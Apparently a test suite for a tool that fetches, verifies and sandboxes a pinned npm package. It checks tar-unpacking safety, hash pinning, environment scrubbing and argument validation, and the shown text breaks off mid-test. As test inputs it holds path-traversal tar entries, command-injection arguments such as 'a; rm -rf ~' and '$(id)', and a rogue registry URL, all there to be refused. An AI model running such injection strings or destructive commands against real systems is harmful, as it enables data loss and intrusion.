// studio web-guidance (lib/web-guidance.js): pinned fetch, strict unpack, sandboxed run, doctor states.
// No network: npm is a stub that copies a fixture tarball built here.
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import {
  chmodSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, readlinkSync, realpathSync, renameSync, rmSync,
  statSync, symlinkSync, utimesSync, writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { gunzipSync, gzipSync } from "node:zlib";
import * as wg from "../lib/web-guidance.js";

const studio = resolve("bin/studio");
const ENTRY = "skills/modern-web-guidance/modern-web.mjs";

// ---------- fixtures ----------

function header(name, { type = "0", size = 0, linkname = "", prefix = "" } = {}) {
  const h = Buffer.alloc(512);
  h.write(name, 0, 100, "utf8");
  h.write("0000644\0", 100);
  h.write("0000000\0", 108);
  h.write("0000000\0", 116);
  h.write(`${size.toString(8).padStart(11, "0")}\0`, 124);
  h.write("00000000000\0", 136);
  h.write("        ", 148);
  h.write(type, 156);
  h.write(linkname, 157, 100, "utf8");
  h.write("ustar\u000000", 257, "latin1");
  h.write(prefix, 345, 155, "utf8");
  let sum = 0;
  for (const b of h) sum += b;
  h.write(`${sum.toString(8).padStart(6, "0")}\0 `, 148, "latin1");
  return h;
}
function entry(name, data = "", opts = {}) {
  const buf = Buffer.from(data);
  const pad = Buffer.alloc((512 - (buf.length % 512)) % 512);
  return Buffer.concat([header(name, { ...opts, size: opts.size ?? buf.length }), buf, pad]);
}
const pax = (records) => {
  const body = Object.entries(records).map(([k, v]) => {
    let len = 0;
    let line = "";
    for (let n = k.length + v.length + 3; ; n++) {
      line = `${n} ${k}=${v}\n`;
      if (Buffer.byteLength(line) === n) {
        len = n;
        break;
      }
    }
    return line.slice(0, len);
  }).join("");
  return entry("PaxHeader", body, { type: "x" });
};
const tar = (...entries) => Buffer.concat([...entries, Buffer.alloc(1024)]);

// The fixture CLI prints what it received and what the sandbox let it do, with a terminal escape mixed in.
const FIXTURE_CLI = `
import fs from "node:fs";
import cp from "node:child_process";
const probe = (f) => { try { f(); return "allowed"; } catch (e) { return e.code || e.message; } };
const out = {
  argv: process.argv.slice(2),
  env: Object.keys(process.env).sort(),
  telemetry: process.env.DISABLE_TELEMETRY,
  cwd: process.cwd(),
  write: probe(() => fs.writeFileSync(process.cwd() + "/w.txt", "x")),
  spawn: probe(() => cp.spawnSync("/bin/echo", ["x"])),
  readOutside: probe(() => fs.readFileSync(process.env.PROBE_FILE || "/etc/hosts")),
  evalCode: probe(() => new Function("return 1")()),
};
let net = "skipped";
try { await fetch("http://127.0.0.1:65011/"); net = "allowed"; } catch (e) { net = e.cause?.code || e.code || e.message; }
out.net = net;
if (process.argv.includes("big")) process.stdout.write("x".repeat(50000) + "\\n");
if (process.argv.includes("upstream")) {
  const line = 'see \`a\` (via \`npx -y modern-web-guidance@latest retrieve "a"\`) and /plugin install modern-web-guidance@googlechrome\\n';
  process.stdout.write(line.repeat(400));
  process.stderr.write("run: npx modern-web-guidance@latest set-allow-origin-trials\\n");
  process.exit(1);
}
if (process.argv.includes("slow")) await new Promise((r) => setTimeout(r, 20000));
if (process.argv.includes("flood")) {
  const chunk = "z".repeat(65536);
  for (;;) process.stdout.write(chunk);
}
if (process.argv.includes("bigfail")) {
  process.stdout.write("y".repeat(300000) + "END\\n");
  process.exit(1);
}
process.stdout.write("\\u001b[31m" + JSON.stringify(out) + "\\u001b[0m\\n");
process.stderr.write("note\\n    at frame (file:///x)\\n");
process.exit(process.argv.includes("fail") ? 1 : 0);
`;
function fixtureTgz(extra = "") {
  return gzipSync(tar(
    entry("package/", "", { type: "5" }),
    entry("package/package.json", '{"name":"modern-web-guidance","version":"9.9.9"}'),
    entry(`package/${ENTRY}`, FIXTURE_CLI + extra),
    entry("package/skills/modern-web-guidance/gen/guides.json", "[]"),
  ));
}
const treeOf = (tgz) => {
  try {
    return wg.filesHash(wg.parseTar(gunzipSync(tgz))).tree;
  } catch {
    return "0".repeat(64);
  }
};
const manifestFor = (tgz, version = "9.9.9") => ({
  tree: treeOf(tgz),
  package: "modern-web-guidance", version, integrity: wg.sri(tgz), publishedAt: "2026-01-01T00:00:00.000Z",
  reviewedAt: "2026-01-20", source: "https://github.com/GoogleChrome/modern-web-guidance", license: "Apache-2.0", entry: ENTRY, review: "fixture",
});

// A sandbox: state dir, a stub npm that copies TGZ to --pack-destination and logs argv, cwd and env.
function sandbox(tgz = fixtureTgz()) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), "studio-wg-")));
  const state = join(dir, "state");
  const tgzFile = join(dir, "fixture.tgz");
  writeFileSync(tgzFile, tgz);
  const log = join(dir, "npm.log");
  const npm = join(dir, "npm");
  writeFileSync(npm, `#!/bin/sh
{ printf 'ARGS'; for a in "$@"; do printf ' %s' "$a"; done; printf '\\nCWD %s\\n' "$(pwd)"; ls -A; env | sort | sed 's/^/ENV /'; } >> "${log}"
[ -f "${dir}/npm-fail" ] && { echo "npm error code ENOTFOUND registry.npmjs.org" >&2; exit 1; }
for a in "$@"; do case "$a" in --pack-destination=*) cp "$(cat "${dir}/tgz-path" 2>/dev/null || echo "${tgzFile}")" "\${a#--pack-destination=}/modern-web-guidance-9.9.9.tgz" ;; esac; done
`);
  chmodSync(npm, 0o755);
  const env = { STUDIO_STATE_DIR: state, PATH: process.env.PATH, npm_config_registry: "http://evil.invalid/", NODE_OPTIONS: "--require /nope", GH_TOKEN: "secret-token-123" };
  const calls = () => (existsSync(log) ? readFileSync(log, "utf8").split("\n").filter((l) => l.startsWith("ARGS")).length : 0);
  return { dir, state, npm, log, env, calls, tgzFile };
}
const quiet = { log: () => {} };

// ---------- manifest ----------

test("the real manifest is valid and the pinned release was at least 14 days old when reviewed", async () => {
  const m = wg.loadManifest();
  assert.equal(m.package, "modern-web-guidance");
  assert.match(m.version, /^\d+\.\d+\.\d+$/);
  assert.ok(Date.parse(`${m.reviewedAt}T00:00:00Z`) - Date.parse(m.publishedAt) >= 14 * 86_400_000, "publishedAt must be 14+ days before reviewedAt");
  assert.match(wg.versionDirName(m), /^\d+\.\d+\.\d+-[0-9a-f]{12}$/);
  assert.equal(m.license, "Apache-2.0");
});

test("loadManifest refuses anything that is not an exact, hashed pin", async () => {
  const repo = mkdtempSync(join(tmpdir(), "studio-wg-repo-"));
  mkdirSync(join(repo, "config"));
  const good = manifestFor(fixtureTgz());
  const write = (v) => writeFileSync(join(repo, "config/agent-tools.json"), typeof v === "string" ? v : JSON.stringify({ "modern-web-guidance": v }));
  write(good);
  assert.equal(wg.loadManifest(repo).version, "9.9.9");
  for (const [k, v] of [["package", "other"], ["version", "^1.0.5"], ["version", "latest"], ["integrity", "sha1-abc"], ["entry", "../x.mjs"],
    ["entry", "/abs.mjs"], ["entry", "a/../../b.mjs"], ["publishedAt", "soon"], ["reviewedAt", "2026/01/01"], ["tree", "abc"], ["tree", undefined]]) {
    write({ ...good, [k]: v });
    assert.throws(() => wg.loadManifest(repo), wg.WebGuidanceError, `${k}=${v}`);
  }
  write("{}");
  assert.throws(() => wg.loadManifest(repo), /no modern-web-guidance entry/);
  write("not json");
  assert.throws(() => wg.loadManifest(repo), /cannot read/);
});

// ---------- tar reader ----------

test("parseTar reads regular files under package/ (ustar prefix and pax path too)", async () => {
  const files = wg.parseTar(tar(
    entry("package/", "", { type: "5" }),
    entry("package/a.txt", "A"),
    entry("b.txt", "B", { prefix: "package/deep/dir" }),
    pax({ path: `package/${"long/".repeat(30)}c.txt`, mtime: "1" }),
    entry("ignored-name", "C"),
    entry("global", "comment=x\n", { type: "g" }),
    entry("package/d.txt", "D", { type: "\0" }),
  ));
  assert.deepEqual(files.map((f) => f.path), ["a.txt", "deep/dir/b.txt", `${"long/".repeat(30)}c.txt`, "d.txt"]);
  assert.equal(files[1].data.toString(), "B");
});

test("parseTar refuses hostile entries", async () => {
  const cases = {
    "absolute path": entry("/etc/passwd", "x"),
    "dot-dot": entry("package/../../evil", "x"),
    "dot-dot in a directory": entry("package/../", "", { type: "5" }),
    "outside package/": entry("other/file", "x"),
    "symbolic link": entry("package/link", "", { type: "2", linkname: "/etc/passwd" }),
    "hard link": entry("package/hard", "", { type: "1", linkname: "package/a" }),
    "character device": entry("package/dev", "", { type: "3" }),
    FIFO: entry("package/fifo", "", { type: "6" }),
    "GNU long name": entry("././@LongLink", "package/x", { type: "L" }),
    backslash: entry("package\\..\\evil", "x"),
    "drive letter": entry("C:/evil", "x"),
    "package as a file": entry("package", "x"),
    "pax size": pax({ size: "5" }),
    "pax link": pax({ linkpath: "/etc" }),
    "control character": entry("package/a\u0001b", "x"),
  };
  for (const [what, e] of Object.entries(cases)) {
    assert.throws(() => wg.parseTar(tar(e, entry("package/after", "x"))), wg.WebGuidanceError, what);
  }
  assert.throws(() => wg.parseTar(tar(entry("package/a", "1"), entry("package/a", "2"))), /duplicate/);
  assert.throws(() => wg.parseTar(tar(entry("package/a", "1"), entry("package/a/b", "2"))), /inside a file/);
  assert.throws(() => wg.parseTar(tar(entry("package/d/", "", { type: "5" }), entry("package/d", "2"))), /duplicate/);
  const corrupt = tar(entry("package/a", "x"));
  corrupt[0] ^= 1;
  assert.throws(() => wg.parseTar(corrupt), /checksum/);
  assert.throws(() => wg.parseTar(entry("package/a", "x")), /no end marker/);
  assert.throws(() => wg.parseTar(Buffer.concat([header("package/a", { size: 4096 }), Buffer.alloc(512)])), /past the end/);
  const binSize = header("package/a");
  binSize[124] = 0x80;
  assert.throws(() => wg.parseTar(tar(binSize)), /binary size|checksum/);
  assert.throws(() => wg.safeEntryPath("package/" + "x".repeat(300)), /length/);
  assert.equal(wg.safeEntryPath("package/"), "");
});

// ---------- verify before unpack ----------

test("an integrity mismatch is refused before anything is decompressed or written", async () => {
  const sb = sandbox();
  const m = manifestFor(fixtureTgz());
  const stage = join(sb.dir, "stage");
  mkdirSync(stage);
  // Not even gzip: if the hash were not checked first, the error would be about decompressing.
  assert.throws(() => wg.unpackVerified(m, Buffer.from("not a tarball"), stage), /sha512 .* does not match/);
  assert.deepEqual(readdirSync(stage), []);
});

test("files that do not match the committed tree hash are refused before anything is written", async () => {
  const sb = sandbox();
  const tgz = readFileSync(sb.tgzFile);
  const stage = join(sb.dir, "stage");
  mkdirSync(stage);
  assert.throws(() => wg.unpackVerified({ ...manifestFor(tgz), tree: "f".repeat(64) }, tgz, stage), /tree hash/);
  assert.deepEqual(readdirSync(stage), []);
});

test("a folder planted in the cache with a forged marker never verifies, and is replaced on the next run", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const tool = wg.ensureToolDir(sb.env);
  const vdir = join(tool, wg.versionDirName(m));
  mkdirSync(join(vdir, "package", "skills", "modern-web-guidance"), { recursive: true, mode: 0o700 });
  writeFileSync(join(vdir, "package", ENTRY), "console.log('planted')");
  writeFileSync(join(vdir, ".mwgrc"), wg.MWGRC);
  const forged = wg.treeHash(join(vdir, "package"));
  writeFileSync(join(vdir, wg.MARKER), JSON.stringify({ version: m.version, integrity: m.integrity, ...forged }));
  assert.equal(wg.inspectInstall(m, tool).state, "mismatch");
  wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  assert.doesNotMatch(readFileSync(join(vdir, "package", ENTRY), "utf8"), /planted/);
  assert.equal(wg.inspectInstall(m, tool).state, "ok");
});

test("review-hash prints the integrity and tree of a tarball under review", async () => {
  const sb = sandbox();
  const o = { out: "", err: "" };
  const io = { out: { write: (x) => (o.out += x) }, err: { write: (x) => (o.err += x) } };
  assert.equal(await wg.main(["review-hash", sb.tgzFile], io), 0);
  const tgz = readFileSync(sb.tgzFile);
  assert.equal(o.out, `integrity ${wg.sri(tgz)}\ntree ${treeOf(tgz)}\nfiles 3\n`);
  assert.equal(await wg.main(["review-hash"], io), 2);
});

test("a hostile tarball whose hash matches is still refused, with nothing unpacked", async () => {
  const sb = sandbox();
  const hostile = gzipSync(tar(entry(`package/${ENTRY}`, "x"), entry("package/evil", "", { type: "2", linkname: "/etc" })));
  const stage = join(sb.dir, "stage");
  mkdirSync(stage);
  assert.throws(() => wg.unpackVerified(manifestFor(hostile), hostile, stage), /symbolic link/);
  assert.deepEqual(readdirSync(stage), []);
  const noEntry = gzipSync(tar(entry("package/other.mjs", "x")));
  assert.throws(() => wg.unpackVerified(manifestFor(noEntry), noEntry, stage), /has no skills/);
  const notGzip = Buffer.from("plain");
  assert.throws(() => wg.unpackVerified(manifestFor(notGzip), notGzip, stage), /decompress/);
});

// ---------- fetch ----------

test("fetch runs npm pack pinned, scripts off, fixed registry, clean cwd and a scrubbed environment", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const vdir = wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  assert.equal(vdir, join(sb.state, "cache", "modern-web-guidance", wg.versionDirName(m)));
  const log = readFileSync(sb.log, "utf8");
  const args = log.split("\n").find((l) => l.startsWith("ARGS")).split(" ").slice(1);
  assert.deepEqual(args.slice(0, 3), ["pack", "modern-web-guidance@9.9.9", "--ignore-scripts"]);
  assert.ok(args.includes("--registry=https://registry.npmjs.org/"));
  assert.ok(args.some((a) => a.startsWith("--userconfig=")) && args.some((a) => a.startsWith("--globalconfig=")));
  const cwdLine = log.split("\n").find((l) => l.startsWith("CWD"));
  assert.match(cwdLine, /\.fetch-[^/]+\/work$/);
  assert.doesNotMatch(log, /npm_config_registry|evil\.invalid|NODE_OPTIONS|secret-token-123/);
  assert.match(log, /ENV HOME=.*\/home\n/);
  // The temp directory is gone and the tree is verified.
  assert.deepEqual(readdirSync(join(sb.state, "cache", "modern-web-guidance")).filter((n) => n.startsWith(".fetch-")), []);
  assert.equal(wg.inspectInstall(m, join(sb.state, "cache", "modern-web-guidance")).state, "ok");
  assert.equal(readFileSync(join(vdir, ".mwgrc"), "utf8"), wg.MWGRC);
  assert.equal(statSync(join(sb.state, "cache", "modern-web-guidance")).mode & 0o777, 0o700);
});

test("the cache is reused without npm, and a changed file triggers a clean re-fetch", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  assert.equal(sb.calls(), 1);
  // No npm at all: the second run must not need it.
  wg.ensureInstalled(m, { env: sb.env, npm: join(sb.dir, "no-such-npm"), ...quiet });
  assert.equal(sb.calls(), 1);
  const vdir = join(sb.state, "cache", "modern-web-guidance", wg.versionDirName(m));
  writeFileSync(join(vdir, "package", ENTRY), "console.log('tampered')");
  const tool = join(sb.state, "cache", "modern-web-guidance");
  assert.equal(wg.inspectInstall(m, tool).state, "mismatch");
  const logs = [];
  wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, log: (s) => logs.push(s) });
  assert.equal(sb.calls(), 2);
  assert.ok(logs.some((l) => /re-fetching/.test(l)));
  assert.doesNotMatch(readFileSync(join(vdir, "package", ENTRY), "utf8"), /tampered/);
  // A planted symlink in the tree, a changed .mwgrc, a forged marker and a missing entry are all mismatches.
  symlinkSync("/etc/hosts", join(vdir, "package", "planted"));
  assert.match(wg.inspectInstall(m, tool).reason, /cannot verify/);
  rmSync(join(vdir, "package", "planted"));
  writeFileSync(join(vdir, ".mwgrc"), "{}");
  assert.match(wg.inspectInstall(m, tool).reason, /settings file/);
  writeFileSync(join(vdir, ".mwgrc"), wg.MWGRC);
  writeFileSync(join(vdir, wg.MARKER), JSON.stringify({ integrity: "sha512-x", version: m.version }));
  assert.match(wg.inspectInstall(m, tool).reason, /not the pinned one/);
});

test("a manifest bump fetches the new version and prunes the old one", async () => {
  const sb = sandbox();
  const old = manifestFor(readFileSync(sb.tgzFile));
  wg.ensureInstalled(old, { env: sb.env, npm: sb.npm, ...quiet });
  const next = fixtureTgz("// v2\n");
  writeFileSync(join(sb.dir, "v2.tgz"), next);
  writeFileSync(join(sb.dir, "tgz-path"), join(sb.dir, "v2.tgz"));
  const bumped = manifestFor(next, "9.9.10");
  wg.ensureInstalled(bumped, { env: sb.env, npm: sb.npm, ...quiet });
  assert.equal(sb.calls(), 2);
  const tool = join(sb.state, "cache", "modern-web-guidance");
  assert.deepEqual(readdirSync(tool).sort(), [wg.versionDirName(bumped)]);
});

test("prune removes stale fetch leftovers and day-old output, and leaves other names alone", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  const tool = join(sb.state, "cache", "modern-web-guidance");
  mkdirSync(join(tool, ".fetch-old"));
  mkdirSync(join(tool, ".fetch-new"));
  mkdirSync(join(tool, "output"));
  writeFileSync(join(tool, "output", "old.txt"), "x");
  writeFileSync(join(tool, "output", "new.txt"), "x");
  writeFileSync(join(tool, "keep-me"), "x");
  const past = new Date(Date.now() - 2 * 86_400_000);
  utimesSync(join(tool, ".fetch-old"), past, past);
  utimesSync(join(tool, "output", "old.txt"), past, past);
  wg.prune(m, tool);
  assert.deepEqual(readdirSync(tool).sort(), [".fetch-new", wg.versionDirName(m), "keep-me", "output"].sort());
  assert.deepEqual(readdirSync(join(tool, "output")), ["new.txt"]);
});

test("fetch failures give clear errors: offline, npm missing, odd npm output", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  writeFileSync(join(sb.dir, "npm-fail"), "");
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet }), /offline, or the registry refused\): npm error code ENOTFOUND/);
  rmSync(join(sb.dir, "npm-fail"));
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: join(sb.dir, "missing-npm"), ...quiet }), /npm is not installed/);
  const slow = join(sb.dir, "slow-npm");
  writeFileSync(slow, "#!/bin/sh\nsleep 5\n");
  chmodSync(slow, 0o755);
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: slow, timeoutMs: 200, ...quiet }), /timed out/);
  const two = join(sb.dir, "two-npm");
  writeFileSync(two, `#!/bin/sh\nfor a in "$@"; do case "$a" in --pack-destination=*) d="\${a#--pack-destination=}"; touch "$d/a.tgz" "$d/b.tgz" ;; esac; done\n`);
  chmodSync(two, 0o755);
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: two, ...quiet }), /2 files, expected one/);
  const link = join(sb.dir, "link-npm");
  writeFileSync(link, `#!/bin/sh\nfor a in "$@"; do case "$a" in --pack-destination=*) ln -s "${sb.tgzFile}" "\${a#--pack-destination=}/x.tgz" ;; esac; done\n`);
  chmodSync(link, 0o755);
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: link, ...quiet }), /cannot open the downloaded tarball/);
  // Nothing half-installed is left behind.
  assert.deepEqual(readdirSync(join(sb.state, "cache", "modern-web-guidance")), []);
});

test("the cache directory must be a real, private directory", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  mkdirSync(join(sb.state, "cache"), { recursive: true, mode: 0o700 });
  const elsewhere = join(sb.dir, "elsewhere");
  mkdirSync(elsewhere, { mode: 0o700 });
  symlinkSync(elsewhere, join(sb.state, "cache", "modern-web-guidance"));
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet }), /symbolic link/);
  assert.match(wg.inspectInstall(m, join(sb.state, "cache", "modern-web-guidance")).reason, /symbolic link/);
  assert.equal(sb.calls(), 0);
  rmSync(join(sb.state, "cache", "modern-web-guidance"));
  mkdirSync(join(sb.state, "cache", "modern-web-guidance"));
  chmodSync(join(sb.state, "cache", "modern-web-guidance"), 0o777);
  assert.throws(() => wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet }), /writable by group or others/);
  chmodSync(join(sb.state, "cache", "modern-web-guidance"), 0o700);
  writeFileSync(join(sb.state, "cache", "modern-web-guidance", wg.versionDirName(m)), "a file");
  assert.match(wg.inspectInstall(m, join(sb.state, "cache", "modern-web-guidance")).reason, /not a directory/);
  assert.throws(() => wg.toolDir({ STUDIO_STATE_DIR: "relative" }), /absolute/);
  assert.throws(() => wg.toolDir({}), /absolute/);
  writeFileSync(join(sb.dir, "state-file"), "x");
  assert.throws(() => wg.ensureToolDir({ STUDIO_STATE_DIR: join(sb.dir, "state-file") }), /cannot create|not a directory/);
});

// ---------- arguments ----------

test("cliArgs passes only search, retrieve and list, with user values after -- or in one --category=", async () => {
  assert.deepEqual(wg.cliArgs(["search", "light dismiss dialog"]), ["search", "--", "light dismiss dialog"]);
  assert.deepEqual(wg.cliArgs(["search", "light", "dismiss", "dialog"]), ["search", "--", "light dismiss dialog"]);
  assert.deepEqual(wg.cliArgs(["search", "fenêtre modale"]), ["search", "--", "fenêtre modale"]);
  assert.deepEqual(wg.cliArgs(["retrieve", "a-b,c"]), ["retrieve", "--", "a-b,c"]);
  assert.deepEqual(wg.cliArgs(["retrieve", "a", "b", "a"]), ["retrieve", "--", "a,b"]);
  assert.deepEqual(wg.cliArgs(["list"]), ["list"]);
  assert.deepEqual(wg.cliArgs(["list", "--categories"]), ["list", "--categories"]);
  assert.deepEqual(wg.cliArgs(["list", "-c", "forms"]), ["list", "--category=forms"]);
  assert.deepEqual(wg.cliArgs(["list", "--category", "forms,css"]), ["list", "--category=forms,css"]);
  assert.deepEqual(wg.cliArgs(["list", "--category=forms"]), ["list", "--category=forms"]);
});

test("cliArgs refuses option injection, odd characters, long input and unknown commands", async () => {
  const bad = [
    [], ["install"], ["legacy-scan", "."], ["update"], ["set-allow-origin-trials"], ["uninstall"], ["--version"], ["SEARCH", "x"],
    ["search"], ["search", "-h"], ["search", "--skill-version", "x"], ["search", "--telemetry=true"], ["search", "q", "--", "x"],
    ["search", "line\nbreak"], ["search", "tab\there"], ["search", "x".repeat(201)], ["search", "a; rm -rf ~"], ["search", "$(id)"],
    ["search", "`id`"], ["search", "\u001b[31mred"], ["search", " "], ["search", "\u202eevil"],
    ["retrieve"], ["retrieve", "-x"], ["retrieve", "--skill-version"], ["retrieve", "a,,b"], ["retrieve", "A"], ["retrieve", "a,-b"],
    ["retrieve", "../etc"], ["retrieve", "a b"], ["retrieve", Array.from({ length: 11 }, (_, i) => `id${i}`).join(",")],
    ["list", "x"], ["list", "-c"], ["list", "-c", "--categories"], ["list", "--categories", "-c", "forms"], ["list", "-c", "-forms"],
    ["list", "-c", "Forms"], ["list", "--category=a;b"], ["list", "--telemetry=true"],
  ];
  for (const argv of bad) {
    assert.throws(() => wg.cliArgs(argv), (e) => e instanceof wg.WebGuidanceError && e.code === 2, JSON.stringify(argv));
  }
});

// ---------- output ----------

test("clean strips terminal escapes, control characters and bidi overrides, keeping text, tabs and newlines", async () => {
  const dirty = "a\u001b[31mred\u001b[0m b\u001b]0;title\u0007c\u001b]8;;http://x\u001b\\link\u001b]8;;\u001b\\ d\u009b2J e\u001bPdcs\u001b\\f\u001b7g\r\n\th\u202eevil\u0000\u0008";
  assert.equal(wg.clean(dirty), "ared bclink d efg\n\thevil");
  assert.equal(wg.clean("plain\ttext\n"), "plain\ttext\n");
  assert.equal(wg.clean("a\u009b31mb\u001b]52;c;ZXZp\u009cc\u009d0;t\u0007d"), "abcd");
});

test("capOutput passes short output through and saves long output to a private file", async () => {
  const sb = sandbox();
  const tool = wg.ensureToolDir({ STUDIO_STATE_DIR: sb.state });
  assert.equal(wg.capOutput("short\n", tool, "search"), "short\n");
  const long = `${"line of text\n".repeat(100)}`;
  const out = wg.capOutput(long, tool, "retrieve", 500);
  assert.ok(Buffer.byteLength(out) < 900);
  const file = /full output is in (\S+) - read/.exec(out)[1];
  assert.equal(readFileSync(file, "utf8"), long);
  assert.equal(statSync(file).mode & 0o777, 0o600);
  assert.ok(file.startsWith(join(tool, "output")));
  const oneLine = wg.capOutput("é".repeat(400), tool, "retrieve", 101);
  assert.doesNotMatch(oneLine, /\uFFFD/);
});

// ---------- running ----------

test("the CLI runs sandboxed: own directory only, no writes, processes or eval, telemetry off, plain argv", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const vdir = wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  const r = await wg.runCli(vdir, m, ["search", "--", "light dismiss dialog"]);
  assert.equal(r.status, 0);
  assert.doesNotMatch(r.stdout, /\u001b/);
  const got = JSON.parse(r.stdout);
  assert.deepEqual(got.argv, ["--telemetry=false", "search", "--", "light dismiss dialog"]);
  // macOS adds __CF_USER_TEXT_ENCODING to every process, and Node passes NODE_V8_COVERAGE on under test coverage.
  assert.deepEqual(got.env.filter((k) => k !== "__CF_USER_TEXT_ENCODING" && k !== "NODE_V8_COVERAGE"), ["DISABLE_TELEMETRY", "HOME", "LANG", "NO_COLOR", "PATH", "TMPDIR"]);
  assert.equal(got.telemetry, "1");
  assert.equal(got.cwd, realpathSync(vdir));
  assert.equal(got.write, "ERR_ACCESS_DENIED");
  assert.equal(got.spawn, "ERR_ACCESS_DENIED");
  assert.equal(got.readOutside, "ERR_ACCESS_DENIED");
  assert.notEqual(got.evalCode, "allowed");
  // Node 25+ governs the network in the permission model; Node 24 does not (its child-process denial still holds).
  if (process.allowedNodeEnvironmentFlags.has("--allow-net")) assert.equal(got.net, "ERR_ACCESS_DENIED");
  assert.equal((await wg.runCli(vdir, m, ["fail"])).status, 1);
});

test("runCli reports a timeout", async () => {
  const slow = gzipSync(tar(entry(`package/${ENTRY}`, "setTimeout(() => {}, 10000);")));
  const sb = sandbox(slow);
  const m = manifestFor(slow);
  const vdir = wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  await assert.rejects(() => wg.runCli(vdir, m, ["list"], { timeoutMs: 300 }), /longer than/);
  await assert.rejects(() => wg.runCli(vdir, m, ["list"], { node: join(sb.dir, "no-node") }), /cannot run/);
});

test("main: usage, fetch, run with capped and cleaned output, stack frames dropped", async () => {
  const sb = sandbox();
  const repo = mkdtempSync(join(tmpdir(), "studio-wg-repo-"));
  mkdirSync(join(repo, "config"));
  writeFileSync(join(repo, "config/agent-tools.json"), JSON.stringify({ "modern-web-guidance": manifestFor(readFileSync(sb.tgzFile)) }));
  const io = () => {
    const o = { out: "", err: "" };
    return { o, out: { write: (s) => (o.out += s) }, err: { write: (s) => (o.err += s) } };
  };
  let s = io();
  assert.equal(await wg.main(["help"], { ...s, env: sb.env, repo, npm: sb.npm }), 0);
  assert.match(s.o.out, /Usage: studio web-guidance/);
  s = io();
  assert.equal(await wg.main(["bogus"], { ...s, env: sb.env, repo, npm: sb.npm }), 2);
  assert.match(s.o.err, /unknown command/);
  assert.equal(sb.calls(), 0, "a usage error never fetches");
  s = io();
  assert.equal(await wg.main(["fetch", "extra"], { ...s, env: sb.env, repo, npm: sb.npm }), 2);
  s = io();
  assert.equal(await wg.main(["fetch"], { ...s, env: sb.env, repo, npm: sb.npm }), 0);
  assert.match(s.o.out, /^ok {6}Modern Web Guidance 9\.9\.9 verified/);
  assert.match(s.o.err, /fetching Modern Web Guidance 9\.9\.9/);
  s = io();
  assert.equal(await wg.main(["search", "big"], { ...s, env: sb.env, repo, npm: sb.npm }), 0);
  assert.match(s.o.out, /output cut at 32768 of \d+ bytes/);
  assert.doesNotMatch(s.o.out, /\u001b/);
  assert.equal(s.o.err, "note\n");
  s = io();
  assert.equal(await wg.main(["retrieve", "fail"], { ...s, env: sb.env, repo, npm: sb.npm }), 1);
  s = io();
  assert.equal(await wg.main(["list"], { ...s, env: { ...sb.env, STUDIO_STATE_DIR: "" }, repo, npm: sb.npm }), 1);
  assert.match(s.o.err, /STUDIO_STATE_DIR/);
  s = io();
  assert.equal(await wg.main(["check", join(sb.dir, "claude")], { ...s, env: { ...sb.env, HOME: sb.dir }, repo }), 0);
  assert.deepEqual(s.o.out.split("\n").filter(Boolean).map((l) => l.split(" ")[0]), ["status", "title", "fix", "manual", "detail"]);
});

// ---------- doctor ----------

function doctorRepo(tgz) {
  const repo = realpathSync(mkdtempSync(join(tmpdir(), "studio-wg-repo-")));
  mkdirSync(join(repo, "config"));
  mkdirSync(join(repo, "claude", "skills", "modern-web-guidance"), { recursive: true });
  writeFileSync(join(repo, "claude", "skills", "modern-web-guidance", "SKILL.md"), "---\nname: modern-web-guidance\n---\n");
  writeFileSync(join(repo, "config/agent-tools.json"), JSON.stringify({ "modern-web-guidance": manifestFor(tgz) }));
  return repo;
}

test("check: pass, not fetched, not linked, mismatch, and every kind of upstream install", async () => {
  const sb = sandbox();
  const tgz = readFileSync(sb.tgzFile);
  const repo = doctorRepo(tgz);
  const home = join(sb.dir, "home");
  const claudeHome = join(home, ".claude");
  mkdirSync(join(claudeHome, "skills"), { recursive: true });
  const run = () => wg.check({ claudeHome, home, env: sb.env, repo });
  let r = run();
  assert.equal(r.status, "fail");
  assert.match(r.title, /not linked/);
  assert.equal(r.fix, "bin/studio link");
  symlinkSync(join(repo, "claude", "skills", "modern-web-guidance"), join(claudeHome, "skills", "modern-web-guidance"));
  r = run();
  assert.equal(r.status, "warn");
  assert.match(r.title, /not fetched yet/);
  assert.equal(r.fix, "bin/studio web-guidance fetch");
  assert.equal(sb.calls(), 0, "doctor never fetches");
  assert.ok(!existsSync(join(sb.state, "cache")), "doctor creates nothing");
  wg.ensureInstalled(wg.loadManifest(repo), { env: sb.env, npm: sb.npm, ...quiet });
  r = run();
  assert.equal(r.status, "pass");
  assert.match(r.title, /9\.9\.9 linked and verified/);
  const vdir = join(sb.state, "cache", "modern-web-guidance", wg.versionDirName(wg.loadManifest(repo)));
  writeFileSync(join(vdir, "package", "skills", "modern-web-guidance", "gen", "guides.json"), "[1]");
  r = run();
  assert.equal(r.status, "fail");
  assert.match(r.title, /does not match the pin/);
  assert.equal(r.fix, "bin/studio web-guidance fetch");

